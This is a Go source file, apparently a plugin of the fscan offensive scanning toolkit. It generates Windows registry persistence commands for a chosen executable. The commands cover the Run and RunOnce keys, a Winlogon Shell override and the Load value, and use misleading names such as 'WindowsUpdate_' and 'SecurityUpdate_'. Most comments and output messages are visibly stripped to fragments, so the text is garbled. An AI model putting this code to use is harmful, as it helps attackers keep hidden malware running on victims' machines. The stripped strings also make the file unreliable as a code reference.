//go:build (plugin_winregistry || !plugin_selective) && windows && !no_local

package local

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// WinRegistryPlugin Windows
//
// -
// -
// -
type WinRegistryPlugin struct {
	plugins.BasePlugin
}

// NewWinRegistryPlugin Windows
func NewWinRegistryPlugin() *WinRegistryPlugin {
	return &WinRegistryPlugin{
		BasePlugin: plugins.NewBasePlugin("winregistry"),
	}
}

// Scan Windows -
func (p *WinRegistryPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	if runtime.GOOS != "windows" {
		output.WriteString("WindowsWindows\n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(": %s", runtime.GOOS),
		}
	}

	// config
	pePath := config.WinPEFile
	if pePath == "" {
		output.WriteString(" -win-pe PE\n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf("PE"),
		}
	}

	//
	if _, err := os.Stat(pePath); os.IsNotExist(err) {
		output.WriteString(fmt.Sprintf("PE: %s\n", pePath))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	//
	if !p.isValidPEFile(pePath) {
		output.WriteString(fmt.Sprintf("PE(.exe.dll): %s\n", pePath))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf("PE"),
		}
	}

	output.WriteString("=== Windows ===\n")
	output.WriteString(fmt.Sprintf("PE: %s\n", pePath))
	output.WriteString(fmt.Sprintf(": %s\n\n", runtime.GOOS))

	//
	registryKeys, err := p.createRegistryPersistence(pePath)
	if err != nil {
		output.WriteString(fmt.Sprintf(": %v\n", err))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	output.WriteString(fmt.Sprintf("%d:\n", len(registryKeys)))
	for i, key := range registryKeys {
		output.WriteString(fmt.Sprintf("  %d. %s\n", i+1, key))
	}
	output.WriteString("\n✓ Windows\n")

	common.LogSuccess(i18n.Tr("winregistry_success", len(registryKeys)))

	return &plugins.Result{
		Success: true,
		Type:    plugins.ResultTypeService,
		Output:  output.String(),
		Error:   nil,
	}
}

// createRegistryPersistence
func (p *WinRegistryPlugin) createRegistryPersistence(pePath string) ([]string, error) {
	absPath, err := filepath.Abs(pePath)
	if err != nil {
		return nil, fmt.Errorf("failed to get absolute path: %w", err)
	}

	var registryEntries []string
	baseName := filepath.Base(absPath)
	baseNameNoExt := baseName[:len(baseName)-len(filepath.Ext(baseName))]

	registryKeys := []struct {
		hive        string
		key         string
		valueName   string
		description string
	}{
		{
			hive:        "HKEY_CURRENT_USER",
			key:         `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`,
			valueName:   fmt.Sprintf("WindowsUpdate_%s", baseNameNoExt),
			description: "Current User Run Key",
		},
		{
			hive:        "HKEY_LOCAL_MACHINE",
			key:         `SOFTWARE\Microsoft\Windows\CurrentVersion\Run`,
			valueName:   fmt.Sprintf("SecurityUpdate_%s", baseNameNoExt),
			description: "Local Machine Run Key",
		},
		{
			hive:        "HKEY_CURRENT_USER",
			key:         `SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`,
			valueName:   fmt.Sprintf("SystemInit_%s", baseNameNoExt),
			description: "Current User RunOnce Key",
		},
		{
			hive:        "HKEY_LOCAL_MACHINE",
			key:         `SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run`,
			valueName:   fmt.Sprintf("AppUpdate_%s", baseNameNoExt),
			description: "WOW64 Run Key",
		},
		{
			hive:        "HKEY_LOCAL_MACHINE",
			key:         `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`,
			valueName:   "Shell",
			description: "Winlogon Shell Override",
		},
		{
			hive:        "HKEY_CURRENT_USER",
			key:         `SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows`,
			valueName:   "Load",
			description: "Windows Load Key",
		},
	}

	for _, regKey := range registryKeys {
		var regCommand string
		var value string

		switch regKey.valueName {
		case "Shell":
			value = fmt.Sprintf("explorer.exe,%s", absPath)
		case "Load":
			value = absPath
		default:
			value = fmt.Sprintf(`"%s"`, absPath)
		}

		regCommand = fmt.Sprintf(`reg add "%s\%s" /v "%s" /t REG_SZ /d "%s" /f`,
			regKey.hive, regKey.key, regKey.valueName, value)

		registryEntries = append(registryEntries, fmt.Sprintf("[%s] %s", regKey.description, regCommand))
	}

	return registryEntries, nil
}

// isValidPEFile PE
func (p *WinRegistryPlugin) isValidPEFile(filePath string) bool {
	ext := strings.ToLower(filepath.Ext(filePath))
	return ext == ".exe" || ext == ".dll"
}

func init() {
	RegisterLocalPlugin("winregistry", func() Plugin {
		return NewWinRegistryPlugin()
	})
}
